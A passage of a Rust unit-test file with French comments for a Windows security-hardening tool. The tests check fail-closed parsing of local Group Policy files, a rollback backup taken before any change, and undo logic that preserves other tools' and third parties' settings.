    // aucune autre étape (Registry.pol, audit.csv, gpt.ini, journaux, gpupdate) n'est appelée
    use crate::baseline::{executer_etapes, Etape};
    use std::cell::RefCell;
    let appels = RefCell::new(Vec::<&str>::new());
    {
        let mut etapes: Vec<Etape> = vec![
            ("sauvegarde du retour arrière", Box::new(|| { appels.borrow_mut().push("sauvegarde"); Err("disque plein".to_string()) })),
            ("Registry.pol", Box::new(|| { appels.borrow_mut().push("pol"); Ok(()) })),
            ("gpt.ini", Box::new(|| { appels.borrow_mut().push("gpt"); Ok(()) })),
        ];
        let e = executer_etapes(&mut etapes).unwrap_err();
        assert!(e.contains("rien n'a été modifié"), "{e}");
        assert!(e.contains("disque plein"), "{e}");
    }
    assert_eq!(*appels.borrow(), vec!["sauvegarde"], "aucune modification après l'échec de la sauvegarde");

    // Échec au milieu : le message dit ce qui est fait et ce qui ne l'est pas, et la suite n'est pas appelée
    let appels = RefCell::new(Vec::<&str>::new());
    {
        let mut etapes: Vec<Etape> = vec![
            ("sauvegarde du retour arrière", Box::new(|| { appels.borrow_mut().push("sauvegarde"); Ok(()) })),
            ("Registry.pol", Box::new(|| { appels.borrow_mut().push("pol"); Ok(()) })),
            ("audit.csv", Box::new(|| { appels.borrow_mut().push("audit"); Err("accès refusé".to_string()) })),
            ("gpt.ini", Box::new(|| { appels.borrow_mut().push("gpt"); Ok(()) })),
        ];
        let e = executer_etapes(&mut etapes).unwrap_err();
        assert!(e.contains("Fait : sauvegarde du retour arrière, Registry.pol."), "{e}");
        assert!(e.contains("Non fait : audit.csv, gpt.ini."), "{e}");
    }
    assert_eq!(*appels.borrow(), vec!["sauvegarde", "pol", "audit"]);

    // Tout réussit : toutes les étapes, dans l'ordre
    let appels = RefCell::new(Vec::<&str>::new());
    {
        let mut etapes: Vec<Etape> = vec![
            ("sauvegarde du retour arrière", Box::new(|| { appels.borrow_mut().push("sauvegarde"); Ok(()) })),
            ("Registry.pol", Box::new(|| { appels.borrow_mut().push("pol"); Ok(()) })),
        ];
        assert!(executer_etapes(&mut etapes).is_ok());
    }
    assert_eq!(*appels.borrow(), vec!["sauvegarde", "pol"]);
}

#[test]
fn baseline_b1_sauvegarde_ecrite_avant_toute_modification() {
    // Câblage : dans appliquer, la sauvegarde est la première étape et le journal n'est plus activé pendant le
    // relevé ; plus aucun « let _ = » sur l'écriture de la sauvegarde
    let src = include_str!("baseline.rs");
    let debut = src.find("pub fn appliquer(").unwrap();
    let corps = &src[debut..src[debut..].find("
pub fn ").map(|i| debut + i).unwrap_or(src.len())];
    let i_sauvegarde = corps.find("(\"sauvegarde du retour arrière\"").expect("étape de sauvegarde");
    let i_pol = corps.find("(\"Registry.pol\"").expect("étape Registry.pol");
    assert!(i_sauvegarde < i_pol, "la sauvegarde passe avant Registry.pol");
    let releve = &corps[..corps.find("let mut etapes").unwrap()];
    assert!(!releve.contains("activer_journal"), "aucun journal activé pendant le relevé");
    assert!(!src.contains("let _ = commun::ecrire(\"baseline-sauvegarde.json\""), "échec d'écriture de la sauvegarde jamais ignoré");
}

/// Dossier temporaire propre à un test de la GPO locale (jamais la vraie GPO du poste)
fn dossier_gpo_test(nom: &str) -> std::path::PathBuf {
    let d = std::env::temp_dir().join(format!("d4t-gpo-{nom}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

fn pol_exemple() -> (Vec<crate::gpo::EntreePol>, Vec<u8>) {
    use crate::gpo::{serialiser_pol, EntreePol};
    // Une stratégie d'un autre outil (Windows Update) et une de deR4Tizer
    let e = vec![
        EntreePol::dword(r"Software\Policies\Microsoft\Windows\WindowsUpdate\AU", "NoAutoUpdate", 0),
        EntreePol::texte(r"Software\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR\Rules", "d4f940ab-401b-4efc-aadc-ad5f3c50688a", "1"),
    ];
    let o = serialiser_pol(&e);
    (e, o)
}

#[test]
fn audit_a_2_2_registry_pol_decode_strict() {
    // Audit du 2026-11-23, A-2-2 : un Registry.pol tronqué, d'en-tête inconnu ou suivi d'octets en trop est une
    // erreur, jamais une liste partielle ou vide qui ferait effacer les stratégies d'autres outils à la réécriture
    use crate::gpo::{decoder_pol, serialiser_pol};
    let (e, o) = pol_exemple();
    assert_eq!(decoder_pol(&o), Ok(e.clone()), "relu à l'identique");
    assert_eq!(serialiser_pol(&decoder_pol(&o).unwrap()), o, "réécrit à l'identique");
    assert_eq!(decoder_pol(b""), Ok(Vec::new()), "fichier vide : rien");
    assert_eq!(decoder_pol(b"PReg\x01\0\0\0"), Ok(Vec::new()), "en-tête seul : rien");
    assert!(decoder_pol(b"XReg\x01\0\0\0").is_err(), "en-tête inconnu");
    assert!(decoder_pol(b"PReg\x02\0\0\0").is_err(), "version inconnue");
    assert!(decoder_pol(b"PRe").is_err(), "en-tête tronqué");
    // Tronqué n'importe où (sauf aux limites d'entrées, qui donnent un fichier valide plus court) : erreur
    let limite = serialiser_pol(&e[..1]).len();
    for n in 1..o.len() {
        if n == 8 || n == limite {
            continue;
        }
        assert!(decoder_pol(&o[..n]).is_err(), "tronqué à {n} octets : jamais partiel");
    }
    let mut trop = o.clone();
    trop.extend(b"x\0");
    assert!(decoder_pol(&trop).is_err(), "octets en trop après la dernière entrée");
    let mut separateur = o.clone();
    separateur[8 + 2 + (e[0].cle.encode_utf16().count() + 1) * 2] = b','; // « ; » après la clé remplacé
    assert!(decoder_pol(&separateur).is_err(), "séparateur vérifié");
    // Aucune panique sur des octets abîmés ; une lecture réussie se réécrit à l'identique
    crate::tests::torturer(&o, &mut |d| {
        // Fichier vide : rien à lire, réécrit avec son seul en-tête
        if let (Ok(l), false) = (decoder_pol(d), d.is_empty()) {
            assert_eq!(serialiser_pol(&l), d, "lecture réussie = fichier entier compris");
        }
    });
}

#[test]
fn audit_a_2_2_registry_pol_rien_ecrit_si_lecture_refusee() {
    // A-2-2 : lecture refusée (fichier tenu par un autre programme), tronquée ou d'en-tête inconnu : Err et fichier
    // inchangé ; absent : créé avec nos seules entrées ; valide avec une entrée étrangère : elle est conservée
    use crate::gpo::{decoder_pol, lire_pol_de, modifier_pol_de, EntreePol};
    use std::os::windows::fs::OpenOptionsExt;
    let d = dossier_gpo_test("pol");
    let f = d.join("Registry.pol");
    let notre = EntreePol::dword(r"Software\Policies\Microsoft\Windows\System", "EnableSmartScreen", 1);
    // Absent : vide, puis créé
    assert_eq!(lire_pol_de(&f), Ok(Vec::new()));
    assert_eq!(modifier_pol_de(&f, &[notre.clone()], &[]), Ok(Vec::new()));
    assert_eq!(decoder_pol(&std::fs::read(&f).unwrap()), Ok(vec![notre.clone()]));
    // Valide avec une entrée étrangère : conservée, la nôtre ajoutée
    let (e, o) = pol_exemple();
    std::fs::write(&f, &o).unwrap();
    modifier_pol_de(&f, &[notre.clone()], &[]).unwrap();
    let relu = decoder_pol(&std::fs::read(&f).unwrap()).unwrap();
    assert!(relu.contains(&e[0]) && relu.contains(&e[1]) && relu.contains(&notre), "{relu:?}");
    // Lecture refusée : fichier tenu sans partage
    std::fs::write(&f, &o).unwrap();
    {
        let _tenu = std::fs::OpenOptions::new().read(true).share_mode(0).open(&f).unwrap();
        let err = modifier_pol_de(&f, &[notre.clone()], &[]).unwrap_err();
        assert!(err.contains("illisible"), "{err}");
    }
    assert_eq!(std::fs::read(&f).unwrap(), o, "rien n'est écrit après une lecture refusée");
    // Tronqué, puis en-tête inconnu : Err, fichier inchangé
    for abime in [o[..o.len() - 3].to_vec(), [b"XReg".as_slice(), &o[4..]].concat()] {
        std::fs::write(&f, &abime).unwrap();
        assert!(modifier_pol_de(&f, &[notre.clone()], &[]).is_err());
        assert_eq!(std::fs::read(&f).unwrap(), abime, "fichier abîmé jamais réécrit");
    }
    // Un dossier à la place du fichier : erreur, pas « vide »
    let f2 = d.join("dossier.pol");
    std::fs::create_dir_all(&f2).unwrap();
    assert!(lire_pol_de(&f2).is_err());
    // Aucun fichier voisin laissé derrière
    let restes: Vec<_> = std::fs::read_dir(&d).unwrap().filter_map(|x| x.ok()).filter(|x| x.file_name().to_string_lossy().ends_with(".tmp")).collect();
    assert!(restes.is_empty(), "fichier voisin laissé");
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn audit_a_2_3_entree_pol_retiree_seulement_si_encore_posee() {
    // Audit du 2026-11-23, A-2-3 : une entrée de Registry.pol n'est retirée que si elle vaut encore la valeur posée ;
    // changée par un tiers (règle ASR passée de l'audit au blocage), elle est gardée et signalée
    use crate::gpo::{fusionner_pol, EntreePol};
    let cle = r"Software\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR\Rules";
    let posee = EntreePol::texte(cle, "regle", "2");
    let etrangere = EntreePol::dword(r"Software\Policies\Microsoft\Windows\WindowsUpdate\AU", "NoAutoUpdate", 0);
    let (r, g) = fusionner_pol(vec![etrangere.clone(), posee.clone()], &[], &[posee.clone()]);
    assert_eq!((r, g), (vec![etrangere.clone()], vec![]), "encore posée : retirée, l'étrangère reste");
    let durcie = EntreePol::texte(cle, "REGLE", "1");
    let (r, g) = fusionner_pol(vec![etrangere.clone(), durcie.clone()], &[], &[posee.clone()]);
    assert_eq!(r, vec![etrangere.clone(), durcie.clone()], "changée par un tiers : gardée");
    assert_eq!(g, vec![durcie.clone()], "et signalée");
    // Un ajout remplace l'entrée de même clé et même nom
    let (r, _) = fusionner_pol(vec![durcie.clone()], &[posee.clone()], &[]);
    assert_eq!(r, vec![posee.clone()]);
}

#[test]
fn audit_a_2_2_audit_csv_lu_en_echec_ferme() {
    // A-2-2 : audit.csv est en UTF-8 ([MS-GPAC] 2.2) ; UTF-16, octets non UTF-8, en-tête inconnu ou valeur hors
    // 0..3 : erreur, jamais « vide » ; les lignes d'options d'audit et d'audit global sont gardées telles quelles
    use crate::gpo::{decoder_audit, lire_audit_de, serialiser_audit, AuditCsv};
    use std::os::windows::fs::OpenOptionsExt;
    let t = "Machine Name,Policy Target,Subcategory,Subcategory GUID,Inclusion Setting,Exclusion Setting,Setting Value\r\n\
             ,System,Audit Logon,{0cce9215-69ae-11d9-bed3-505054503030},Success and Failure,,3\r\n\
             ,System,Option:CrashOnAuditFail,,Disabled,,0\r\n\
             ,System,FileGlobalSacl,,\"S:(AU;SA;FA;;;WD)\",,\r\n";
    let a = decoder_audit(t.as_bytes()).unwrap();
    assert_eq!(a.lignes, vec![("{0CCE9215-69AE-11D9-BED3-505054503030}".to_string(), "Audit Logon".to_string(), 3)]);
    assert_eq!(a.autres, vec![",System,Option:CrashOnAuditFail,,Disabled,,0", ",System,FileGlobalSacl,,\"S:(AU;SA;FA;;;WD)\",,"]);
    assert_eq!(decoder_audit(serialiser_audit(&a).as_bytes()), Ok(a.clone()), "réécrit sans rien perdre");
    assert_eq!(decoder_audit(&[b"\xEF\xBB\xBF".as_slice(), t.as_bytes()].concat()), Ok(a.clone()), "marque UTF-8 admise");
    assert_eq!(decoder_audit(b""), Ok(AuditCsv::default()), "vide : rien");
    let utf16: Vec<u8> = [0xFFu8, 0xFE].into_iter().chain(t.encode_utf16().flat_map(|c| c.to_le_bytes())).collect();
    assert!(decoder_audit(&utf16).unwrap_err().contains("UTF-16"));
    assert!(decoder_audit(&[t.as_bytes(), b",System,\xE9v\xE9nement,,x,,0\r\n"].concat()).is_err(), "ANSI : erreur");
    assert!(decoder_audit(b"Nom,Valeur\r\n,System,x,{0CCE9215-69AE-11D9-BED3-505054503030},Success,,1\r\n").is_err(), "en-tête inconnu");
    assert!(decoder_audit(t.replace(",,3", ",,7").as_bytes()).is_err(), "valeur hors 0..3");
    // Prérelecture de #270 : sous-catégorie en double, ou d'une autre forme (gardée telle quelle, elle se
    // retrouverait en double avec celle écrite par deR4Tizer) : refus
    let ligne = ",System,Audit Logon,{0CCE9215-69AE-11D9-BED3-505054503030},Success,,1\r\n";
    assert!(decoder_audit(format!("{t}{ligne}").as_bytes()).unwrap_err().contains("double"), "en double");
    assert!(decoder_audit(format!("{t},System,Audit Logon,{{0CCE9215-69AE-11D9-BED3-505054503030}},Success,,1,x\r\n").as_bytes()).is_err(), "8 colonnes");
    assert!(decoder_audit(format!("{t},Autre,Audit Logon,{{0CCE9215-69AE-11D9-BED3-505054503030}},Success,,1\r\n").as_bytes()).is_err(), "autre cible");
    crate::tests::torturer(t.as_bytes(), &mut |d| { let _ = decoder_audit(d); });
    // Fichier tenu par un autre programme : erreur ; absent : vide
    let d = dossier_gpo_test("audit");
    let f = d.join("audit.csv");
    assert_eq!(lire_audit_de(&f), Ok(AuditCsv::default()));
    std::fs::write(&f, t).unwrap();
    {
        let _tenu = std::fs::OpenOptions::new().read(true).share_mode(0).open(&f).unwrap();
        assert!(lire_audit_de(&f).is_err());
    }
    assert_eq!(lire_audit_de(&f), Ok(a));
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn audit_a_2_2_gpt_ini_lu_en_echec_ferme() {
    // A-2-2 : gpt.ini illisible, pas en UTF-8 ou à version illisible : erreur, rien n'est écrit
    use crate::gpo::{marquer_gpt_de, maj_gpt};
    use std::os::windows::fs::OpenOptionsExt;
    let t = maj_gpt("[General]\r\ngPCUserExtensionNames=[{X}]\r\nVersion=65538\r\n", false).unwrap();
    assert!(t.contains("Version=65539") && t.contains("gPCUserExtensionNames=[{X}]"), "{t}");
    assert!(maj_gpt("[General]\r\nVersion=abc\r\n", false).is_err(), "version illisible");
    assert!(maj_gpt("", true).unwrap().contains("Version=1"), "absent : première version");
    crate::tests::torturer_texte("[General]\r\ngPCMachineExtensionNames=[{A}{B}]\r\nVersion=65538\r\n", &mut |g| { let _ = maj_gpt(g, true); });
    let d = dossier_gpo_test("gpt");
    let f = d.join("gpt.ini");
    std::fs::write(&f, b"[General]\r\ndisplayName=Strat\xE9gie\r\nVersion=3\r\n").unwrap();
    assert!(marquer_gpt_de(&f, false).is_err(), "encodage non prévu");
    assert_eq!(std::fs::read(&f).unwrap(), b"[General]\r\ndisplayName=Strat\xE9gie\r\nVersion=3\r\n");
    std::fs::write(&f, b"[General]\r\nVersion=3\r\n").unwrap();
    {
        let _tenu = std::fs::OpenOptions::new().read(true).share_mode(0).open(&f).unwrap();
        assert!(marquer_gpt_de(&f, false).is_err());
    }
    assert_eq!(std::fs::read(&f).unwrap(), b"[General]\r\nVersion=3\r\n", "rien n'est écrit");
    marquer_gpt_de(&f, false).unwrap();
    assert!(std::fs::read_to_string(&f).unwrap().contains("Version=4"));
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn audit_a_2_2_ecriture_d_un_bloc_sans_changer_les_droits() {
    // A-2-2 : remplacement d'un bloc seulement si les droits du fichier voisin sont ceux de l'original ; sinon (ou
    // droits illisibles), réécriture en place qui garde les droits
    use crate::gpo::{ecrire_d_un_bloc, mode_ecriture, ModeEcriture};
    use crate::natif::{lire_securite, Ace, Securite};
    let s = Securite { proprietaire: "S-1-5-32-544".into(), protege: false, aces: vec![Ace { autorise: true, masque: 0x1F01FF, sid: "S-1-5-18".into(), heritage_seul: false }], ace_inconnue: false };
    assert_eq!(mode_ecriture(Some(&s), Some(&s.clone())), ModeEcriture::Remplacer);
    assert_eq!(mode_ecriture(None, Some(&s)), ModeEcriture::EnPlace, "droits de l'original illisibles");
    assert_eq!(mode_ecriture(Some(&s), None), ModeEcriture::EnPlace);
    let mut autre = s.clone();
    autre.aces.push(Ace { autorise: true, masque: 0x1200A9, sid: "S-1-5-11".into(), heritage_seul: false });
    assert_eq!(mode_ecriture(Some(&autre), Some(&s)), ModeEcriture::EnPlace, "DACL différente");
    let mut protege = s.clone();
    protege.protege = true;
    assert_eq!(mode_ecriture(Some(&protege), Some(&s)), ModeEcriture::EnPlace, "héritage coupé sur l'original");
    let mut proprio = s.clone();
    proprio.proprietaire = "S-1-5-18".into();
    assert_eq!(mode_ecriture(Some(&proprio), Some(&s)), ModeEcriture::EnPlace, "propriétaire différent");
    let mut inconnue = s.clone();
    inconnue.ace_inconnue = true;
    assert_eq!(mode_ecriture(Some(&inconnue), Some(&inconnue.clone())), ModeEcriture::EnPlace, "entrée non reconnue");
    // Sur disque : contenu remplacé, droits inchangés, aucun fichier voisin laissé
    let d = dossier_gpo_test("bloc");
    let f = d.join("Registry.pol");
    ecrire_d_un_bloc(&f, b"un").unwrap();
    let avant = lire_securite(&f).unwrap();
    ecrire_d_un_bloc(&f, b"deux").unwrap();
    assert_eq!(std::fs::read(&f).unwrap(), b"deux");
    let apres = lire_securite(&f).unwrap();
    assert_eq!((apres.aces, apres.protege), (avant.aces, avant.protege), "droits inchangés");
    assert_eq!(std::fs::read_dir(&d).unwrap().count(), 1, "aucun fichier voisin laissé");
    // S270-02 : fichiers voisins orphelins d'un arrêt brutal retirés à l'écriture suivante, motif exact seulement
    use crate::gpo::est_voisin_orphelin;
    assert!(est_voisin_orphelin("Registry.pol.d4t-1234.tmp", "Registry.pol"));
    for n in ["Registry.pol.d4t-.tmp", "Registry.pol.d4t-12a.tmp", "Registry.pol.d4t-1234.tmp.x", "audit.csv.d4t-1.tmp", "xRegistry.pol.d4t-1.tmp", "Registry.pol"] {
        assert!(!est_voisin_orphelin(n, "Registry.pol"), "{n}");
    }
    for n in ["Registry.pol.d4t-99999.tmp", "Registry.pol.d4t-x.tmp", "audit.csv.d4t-1.tmp"] {
        std::fs::write(d.join(n), b"x").unwrap();
    }
    ecrire_d_un_bloc(&f, b"trois").unwrap();
    assert!(!d.join("Registry.pol.d4t-99999.tmp").exists(), "orphelin retiré");
    assert!(d.join("Registry.pol.d4t-x.tmp").exists() && d.join("audit.csv.d4t-1.tmp").exists(), "autres fichiers jamais touchés");
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn audit_a_2_2_sauvegarde_d_origine_verifiee() {
    // A-2-2 : copie de l'origine relue et comparée ; original illisible : refus et copie incomplète retirée ;
    // dossier présent avec un fichier manquant : dit, jamais refait
    use crate::baseline::sauvegarder_fichiers_gpo_dans;
    use std::os::windows::fs::OpenOptionsExt;
    let d = dossier_gpo_test("origine");
    let racine = d.join("GroupPolicy");
    let copie = d.join("gpo-origine");
    std::fs::create_dir_all(racine.join("Machine")).unwrap();
    std::fs::write(racine.join("gpt.ini"), b"[General]\r\nVersion=1\r\n").unwrap();
    std::fs::write(racine.join(r"Machine\Registry.pol"), pol_exemple().1).unwrap();
    // Original tenu par un autre programme : refus, aucune copie gardée
    {
        let _tenu = std::fs::OpenOptions::new().read(true).share_mode(0).open(racine.join(r"Machine\Registry.pol")).unwrap();
        assert!(sauvegarder_fichiers_gpo_dans(&racine, &copie).is_err());
    }
    assert!(!copie.exists(), "copie incomplète retirée, reprise la fois suivante");
    // Copie vérifiée ; audit.csv absent à l'origine : rien à copier
    assert_eq!(sauvegarder_fichiers_gpo_dans(&racine, &copie), Ok(String::new()));
    assert_eq!(std::fs::read(copie.join("Registry.pol")).unwrap(), pol_exemple().1);
    assert!(!copie.join("audit.csv").exists());
    // Déjà prise : jamais refaite, même si l'original a changé
    std::fs::write(racine.join("gpt.ini"), b"[General]\r\nVersion=2\r\n").unwrap();
    assert_eq!(sauvegarder_fichiers_gpo_dans(&racine, &copie), Ok(String::new()));
    assert_eq!(std::fs::read(copie.join("gpt.ini")).unwrap(), b"[General]\r\nVersion=1\r\n");
    // Copie qui manque alors que l'original existe : dit, pas refaite
    std::fs::remove_file(copie.join("gpt.ini")).unwrap();
    let note = sauvegarder_fichiers_gpo_dans(&racine, &copie).unwrap();
    assert!(note.contains("gpt.ini") && note.contains("incomplète"), "{note}");
    assert!(!copie.join("gpt.ini").exists(), "jamais refaite");
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn audit_a_2_3_annulation_respecte_un_durcissement_tiers() {
    // Audit du 2026-11-23, A-2-3 : la valeur actuelle n'est remise (ou supprimée) que si elle est celle posée par
    // deR4Tizer ou déjà celle d'origine ; sinon elle est laissée, et le message le dit
    use crate::baseline::{a_remettre, message_laissees, Decision};
    assert_eq!(a_remettre("2", Some("0"), Some("1")), Decision::Laisser, "règle ASR passée en blocage par un tiers");
    assert_eq!(a_remettre("1", None, Some("2")), Decision::Laisser, "RunAsPPL posé à 2 par un tiers");
    assert_eq!(a_remettre("1", Some("0"), Some("1")), Decision::RemettreOrigine, "actuelle = posée : origine remise");
    assert_eq!(a_remettre("1", Some("0"), Some(" 1 ")), Decision::RemettreOrigine);
    assert_eq!(a_remettre("1", Some("0"), Some("0")), Decision::RemettreOrigine, "déjà l'origine : remise sans effet");
    assert_eq!(a_remettre("1", None, Some("1")), Decision::Supprimer, "absente à l'origine et actuelle = posée : suppression");
    assert_eq!(a_remettre("1", None, None), Decision::Supprimer, "déjà absente");
    assert_eq!(a_remettre("1", Some("0"), None), Decision::Laisser, "retirée par un tiers : laissée");
    // Prérelecture de #270 : la valeur d'une règle plus stricte encore appliquée (ou annulée en même temps) n'est pas
    // « un tiers » ; une valeur durcie ou effacée par un tiers l'est
    use crate::baseline::decision_annulation;
    let posees = |l: &[&str]| l.iter().map(|s| s.to_string()).collect::<Vec<_>>();
    assert_eq!(decision_annulation(&posees(&["2", "1"]), Some("0"), Some("1")), Decision::RemettreOrigine, "accès contrôlé : blocage encore appliqué");
    assert_eq!(decision_annulation(&posees(&["2"]), Some("0"), Some("1")), Decision::Laisser, "durcie par un tiers");
    assert_eq!(decision_annulation(&posees(&["2"]), Some("0"), None), Decision::Laisser, "effacée par un tiers");
    assert_eq!(decision_annulation(&posees(&["2"]), None, Some("2")), Decision::Supprimer);
    assert_eq!(message_laissees(&[]), "");
    let m = message_laissees(&(0..7).map(|i| format!("r{i}")).collect::<Vec<_>>());
    assert!(m.contains("r4") && !m.contains("r5") && m.contains("et 2 autre(s)"), "{m}");
    // Câblage : décision prise avant toute écriture du registre, entrée retirée avec sa valeur posée, entrées gardées
    // de Registry.pol jamais écrasées après gpupdate
    let src = include_str!("baseline.rs");
    let d = src.find("pub fn annuler(").unwrap();
    let corps = &src[d..d + src[d..].find("\npub fn ").unwrap()];
    let decision = corps.find("== Decision::Laisser").expect("décision dans annuler");
    assert!(decision < corps.find("k.set_value(nom, &d)").unwrap(), "décision avant l'écriture");
    assert!(corps.contains("retraits.push(entree(cle, nom, catalogue));"), "retrait avec la valeur posée");
    assert!(!corps.contains("retraits.push(EntreePol::dword(cle, nom, 0));"));
    assert!(corps.contains("valeurs_a_remettre.retain(|(c, nm, _, _, _)| !gardees_pol.borrow()"));
    // D1 (prérelecture de #270) : valeur d'un tiers (durcie ou effacée directement dans le registre) ; l'entrée posée
    // de Registry.pol est retirée (sinon gpupdate remettrait la valeur posée), la valeur lue avant l'annulation est
    // rétablie après gpupdate, et un échec garde la règle dans la sauvegarde
    let laisser = &corps[decision..];
    let fin_branche = laisser.find("continue;").unwrap();
    assert!(laisser[..fin_branche].contains("retraits.push(entree(cle, nom, catalogue));"), "entrée posée retirée aussi pour une valeur d'un tiers");
    assert!(laisser[..fin_branche].contains("tiers.push((cle.to_string(), nom.to_string(), actuelle, texte, r.id));"), "valeur du tiers gardée pour être rétablie");
    let gp = corps.find("let echec_gpupdate = gpo::gpupdate().err();").unwrap();
    assert!(corps.find("if retablir_valeur(c, nm, v.as_deref(), *texte) {").expect("rétablie") > gp, "rétablie après gpupdate");
    assert!(corps.contains("tiers_echecs.push(("), "échec de rétablissement retenu");
    assert!(corps.contains(".chain(tiers_echecs.iter().map(|x| x.1)).collect();"), "règle gardée dans la sauvegarde");
    assert!(corps.contains("valeurs_posees(&appliquees, catalogue, cle, nom)"), "valeurs des règles appliquées : pas « un tiers »");
    // S270-03 (réaudit de #270) : seul « introuvable » vaut absente ; clé illisible, lecture en échec ou type non lu
    // (QWORD, MULTI_SZ) : illisible, jamais confondu avec une valeur effacée par un tiers
    use crate::baseline::{classer_lecture, message_illisibles, LectureRegistre::{Absente, Illisible, Valeur}};
    use std::io::ErrorKind::{InvalidData, NotFound, PermissionDenied};
    assert_eq!(classer_lecture(Err(NotFound), Err(NotFound), Err(NotFound)), Absente, "clé introuvable");
    assert_eq!(classer_lecture(Ok(()), Err(NotFound), Err(NotFound)), Absente, "valeur introuvable");
    assert!(matches!(classer_lecture(Err(PermissionDenied), Err(PermissionDenied), Err(PermissionDenied)), Illisible(_)), "clé illisible");
    assert!(matches!(classer_lecture(Ok(()), Err(PermissionDenied), Err(PermissionDenied)), Illisible(_)), "lecture en échec");
    assert!(matches!(classer_lecture(Ok(()), Err(InvalidData), Err(InvalidData)), Illisible(_)), "type non lu (QWORD)");
    assert_eq!(classer_lecture(Ok(()), Ok(1), Err(InvalidData)), Valeur("1".into()));
    assert_eq!(classer_lecture(Ok(()), Err(InvalidData), Ok("2".into())), Valeur("2".into()), "texte (règle ASR)");
    assert!(message_illisibles(&["r : c\\n".into()]).contains("illisible"));
    // Câblage : la branche illisible passe avant la décision, ne retire rien, garde la règle et le dit
    let lecture = corps.find("let actuelle = match lire_registre_etat(cle, nom) {").expect("lecture qui distingue introuvable");
    let branche = &corps[lecture..];
    let illisible = &branche[branche.find("LectureRegistre::Illisible(e) => {").unwrap()..];
    let fin = illisible.find("continue;").unwrap();
    assert!(illisible[..fin].contains("remise = false;") && illisible[..fin].contains("illisibles.push("), "règle gardée et dite");
    assert!(!illisible[..fin].contains("retraits.push") && !illisible[..fin].contains("tiers.push"), "ni retrait ni rétablissement");
    assert!(lecture < decision, "lecture classée avant la décision");
    assert!(!corps.contains("let actuelle = lire_registre(cle, nom);"), "plus de lecture qui confond absente et illisible");
    assert!(corps.contains("message_illisibles(&illisibles)"));
    assert!(src.contains("efface && lire_registre_etat(cle, nom) == LectureRegistre::Absente"), "effacement vérifié sans confondre");
}

#[test]
fn audit_a_2_2_cablage_lecture_avant_ecriture() {
    // A-2-2 : appliquer et annuler lisent la GPO en échec fermé avant toute écriture ; plus aucune lecture qui vaut
    // « vide » sur erreur, plus de copie d'origine ignorée
    let g = include_str!("gpo.rs");
    assert!(!g.contains("else { return Vec::new() }"), "lecture en échec = vide");
    assert!(!g.contains("read_to_string(&f).unwrap_or_default()"));
    assert!(!g.contains(concat!("fs::", "write(fichier_")), "écriture directe sans fichier voisin");
    let b = include_str!("baseline.rs");
    assert!(!b.contains(concat!("let _ = std::fs::", "copy")), "copie d'origine non vérifiée");
    let d = b.find("pub fn appliquer(").unwrap();
    let corps = &b[d..d + b[d..].find("\npub fn ").unwrap()];
    let lecture = corps.find("lire_gpo_avant_ecriture(&sauvegarde)?").expect("lecture vérifiée dans appliquer");
    assert!(lecture < corps.find("sauvegarder_fichiers_gpo()").unwrap() && lecture < corps.find("let mut etapes").unwrap());
    let d = b.find("pub fn annuler(").unwrap();
    let corps = &b[d..d + b[d..].find("\npub fn ").unwrap()];
    assert!(corps.find("lire_gpo_avant_ecriture(&sauvegarde)?").expect("lecture vérifiée dans annuler") < corps.find("set_value").unwrap(), "avant toute écriture du registre");
    // D-17, S-D2 : les copies d'une réécriture interrompue puis les fichiers vides sont refusés dans cette lecture
    let d = b.find("fn lire_gpo_avant_ecriture(").unwrap();
    let corps = &b[d..d + b[d..].find("\n}").unwrap()];
    let copies = corps.find("refus_copies(&gpo::racine())?").expect("copies contrôlées avant toute écriture");
    let vides = corps.find("vides_admis(&dossier_gpo_origine(), sauvegarde.regles.values()").expect("fichiers vides jugés avec la sauvegarde");
    assert!(copies < vides && vides < corps.find("gpo::lire_pol(vide.pol)?").unwrap());
    assert!(corps.contains("gpo::lire_gpt(vide.gpt)?") && corps.contains("gpo::lire_audit(vide.audit)?"));
    // S-D5 : la lecture fusionnée refuse aussi le vide, à l'application comme à l'annulation
    assert_eq!(b.matches("vide.pol)").count(), 3, "lecture, application, annulation");
    assert_eq!(b.matches("gpo::marquer_gpt(audit_modifie, vide.gpt)").count(), 2);
    // S-D2 : une étape en échec de l'annulation ne dit jamais « rien n'a été modifié »
    let d = b.find("pub fn annuler(").unwrap();
    let corps = &b[d..d + b[d..].find("\npub fn ").unwrap()];
    let faite = corps.find("vec![(\"remise du registre, de l'audit et des journaux\", Box::new(|| Ok(())))]").expect("étape déjà faite");
    assert!(faite < corps.find("(\"Registry.pol\"").unwrap());
}

#[test]
fn audit_s_d1_gpupdate_en_echec_remise_et_relecture_faites() {
    // S-D1, D-05 : gpupdate n'est plus une étape de l'annulation ; en échec, remise, rétablissement et relecture sont
    // faits, et les règles qu'il n'a pas pu vérifier reviennent dans la sauvegarde
    use crate::baseline::a_reverifier;
    let o = |m: &str| vec![(m.to_string(), Some("0".to_string()))];
    assert!(a_reverifier(&o(r"reg|SOFTWARE\X|Y")) && a_reverifier(&o("audit|{G}|N")));
    assert!(!a_reverifier(&o("journal|Microsoft-Windows-DNS-Client/Operational")) && !a_reverifier(&o("taille|Security")) && !a_reverifier(&[]));
    // R-3 : règle de taille d'un journal : remise par wevtutil, jamais gardée (forcer_tailles la reposerait au démarrage)
    let taille = [o(r"reg|SOFTWARE\Policies\Microsoft\Windows\EventLog\Security|MaxSize"), o("taille|Security")].concat();
    assert!(!a_reverifier(&taille), "règle de taille");
    assert!(a_reverifier(&[o(r"reg|SOFTWARE\X|Y"), o("journal|J")].concat()), "témoin : registre et journal");
    let b = include_str!("baseline.rs");
    let d = b.find("pub fn annuler(").unwrap();
    let corps = &b[d..d + b[d..].find("\npub fn ").unwrap()];
    assert!(!corps.contains("Box::new(gpo::gpupdate)"), "plus une étape");
    let gp = corps.find("let echec_gpupdate = gpo::gpupdate().err();").expect("gpupdate, sans sortie");
    assert!(corps.find("executer_etapes(&mut etapes)").unwrap() < gp);
    let fin = corps.find("if echec_gpupdate.is_some() || !pas_remises.is_empty()").expect("échec dit");
    let entre = &corps[gp..fin];
    assert!(!entre.contains("return"), "aucune sortie avant la relecture");
